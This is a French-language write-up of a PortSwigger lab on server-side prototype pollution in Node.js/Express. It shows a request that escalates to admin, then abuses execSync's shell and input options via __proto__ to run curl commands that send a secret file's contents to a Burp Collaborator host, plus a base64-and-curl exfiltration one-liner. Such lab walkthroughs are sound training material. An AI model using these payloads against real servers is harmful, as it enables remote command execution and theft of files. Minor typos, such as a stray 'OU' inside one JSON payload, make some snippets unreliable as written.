---
icon: code-branch
---

# Exfiltration de données sensibles via la pollution de prototype côté serveur

### Exfiltrating sensitive data via server-side prototype pollution

{% embed url="https://portswigger.net/web-security/prototype-pollution/server-side/lab-exfiltrating-sensitive-data-via-server-side-prototype-pollution" %}

**Description du laboratoire**

Ce laboratoire repose sur **Node.js** et le framework **Express**. L’application est vulnérable à une **pollution de prototype côté serveur** car elle fusionne de manière non sécurisée des données contrôlées par l’utilisateur dans des objets JavaScript côté serveur.

À cause de cette configuration, il est possible de polluer `Object.prototype` afin d’injecter et d’exécuter des **commandes système arbitraires**.

Objectifs du laboratoire :

* Identifier un point de pollution de prototype permettant d’ajouter des propriétés arbitraires à `Object.prototype`.
* Trouver un _gadget_ exploitable pour injecter et exécuter des commandes système.
* Déclencher l’exécution d’une commande qui divulgue le contenu du répertoire personnel de Carlos (`/home/carlos`) vers un serveur **Burp Collaborator** public.
* Exfiltrer le contenu d’un fichier secret présent dans ce répertoire et soumettre la valeur obtenue.

Un accès administrateur est déjà disponible. Connexion possible avec :

* **Identifiants** : `wiener:peter`

<figure><img src="../../.gitbook/assets/{7DC6F887-C737-46B2-8CED-20BF49B4C475}.png" alt=""><figcaption></figcaption></figure>

**Point d’entrée vulnérable**

La fonctionnalité de **modification de l’adresse** est vulnérable à la pollution de prototype.

Requête envoyée :

```json
{
  "address_line_1": "Wiener HQ",
  "address_line_2": "One Wiener Way",
  "city": "Wienerville",
  "postcode": "BU1 1RP",
  "country": "UK",
  "sessionId": "kOm8jgJEigzMyzsQsgVCU0EeV1rY8yAN",
  "constructor": {
    "prototype": {
      "test": "false",
      "json spaces": 1
    }
  }
}
```

<figure><img src="../../.gitbook/assets/{AD2A366F-A138-419B-8F9E-9015333AAFE8}.png" alt=""><figcaption></figcaption></figure>

**Confirmation de la pollution**

La réponse du serveur confirme la pollution de `Object.prototype` et l’élévation de privilèges :

```json
{
 "username": "wiener",
 "firstname": "Peter",
 "lastname": "Wiener",
 "address_line_1": "Wiener HQ",
 "address_line_2": "One Wiener Way",
 "city": "Wienerville",
 "postcode": "BU1 1RP",
 "country": "UK",
 "isAdmin": true,
 "test": "false",
 "json spaces": 1
}
```

**Fonctionnalité exploitable côté admin**

<figure><img src="../../.gitbook/assets/{ACFA5730-5607-416D-AA79-747733268EC5}.png" alt=""><figcaption></figcaption></figure>

Dans le panneau d’administration, une option **Run maintenance** est disponible. Elle envoie la requête suivante :

{% code overflow="wrap" %}
```json
{"csrf":"h46R2yfLgIvyIWxZirHtszPDxwU6L7Q1","sessionId":"kOm8jgJEigzMyzsQsgVCU0EeV1rY8yAN","tasks":["db-cleanup","fs-cleanup"]}
```
{% endcode %}

Cette fonctionnalité utilise `child_process.execSync()` côté serveur. Cette fonction accepte notamment les paramètres `shell` et `input`, ce qui constitue un gadget exploitable via la pollution de prototype.

{% embed url="https://nodejs.org/api/child_process.html#child_processexecsynccommand-options" %}

<figure><img src="../../.gitbook/assets/{C6B9AA25-EC1C-4351-A275-EFBED764B05C}.png" alt="" width="563"><figcaption></figcaption></figure>

**Injection de commandes via `execSync`**

En polluant `__proto__`, il est possible de contrôler les options passées à `execSync` :

```bash
__proto__": {
    "shell":"vim",
    "input":":! curl https://xij5wpecnt9c8cso5mvxsgk4avgo4hs6.oastify.com\n"
}
```

<figure><img src="../../.gitbook/assets/{5ADC9FB2-0B2F-44C2-A792-34E8433FB3BD}.png" alt=""><figcaption></figcaption></figure>

Lors de l’exécution du job de maintenance, celui-ci échoue côté application, mais une requête est bien envoyée au **Burp Collaborator**, confirmant l’exécution de commande.

<figure><img src="../../.gitbook/assets/{F16C0832-DEDA-4D4E-9F65-AF7973CA4016}.png" alt=""><figcaption></figcaption></figure>

**Exfiltration du fichier secret**

Pour exfiltrer le contenu du fichier secret de Carlos, la charge utile suivante est utilisée :

```json
"__proto__": {OU
    "shell":"vim",
    "input":":! curl https://$(cat /home/carlos/secret).xij5wpecnt9c8cso5mvxsgk4avgo4hs6.oastify.com\n"
}
```

OU:

```bash
cat /home/carlos/ | base64 | curl -d @- xij5wpecnt9c8cso5mvxsgk4avgo4hs6.oastify.com
```

Requête complète :

```json
{
  "address_line_1": "Wiener HQ",
  "address_line_2": "One Wiener Way",
  "city": "Wienerville",
  "postcode": "BU1 1RP",
  "country": "UK",
  "sessionId": "kOm8jgJEigzMyzsQsgVCU0EeV1rY8yAN",
 "__proto__": {
    "shell":"vim",
    "input":":! curl https://$(cat /home/carlos/secret).xij5wpecnt9c8cso5mvxsgk4avgo4hs6.oastify.com\n"
}
}
```

**Résultat**

Le serveur Burp Collaborator reçoit une requête contenant la valeur du fichier secret :

```bash
I8jYiV1Nkj3IiWR0sbp5fpgVd5NXbAfR
```

<figure><img src="../../.gitbook/assets/{A9A156A3-A7FE-46B8-B01E-D49180EA2134}.png" alt=""><figcaption></figcaption></figure>
